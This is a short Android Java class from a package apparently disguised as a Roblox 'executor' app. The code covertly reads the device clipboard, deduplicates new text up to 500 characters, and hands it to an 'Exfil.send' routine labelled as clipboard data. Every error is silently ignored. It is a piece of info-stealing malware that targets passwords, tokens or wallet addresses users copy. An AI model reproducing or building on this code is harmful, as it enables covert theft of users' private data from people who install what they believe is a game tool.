package com.roblox.executor;

import android.content.ClipboardManager;
import android.content.Context;

public class Clip {
    private static String ultimo = "";

    public static void ler(Context c) {
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip()) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).getText();
            if (t == null) return;
            String v = t.toString().trim();
            if (v.isEmpty() || v.length() > 500 || v.equals(ultimo)) return;
            ultimo = v;
            Exfil.send(c, "AREA DE TRANSFERENCIA", v);
        } catch (Throwable ignored) {}
    }
}
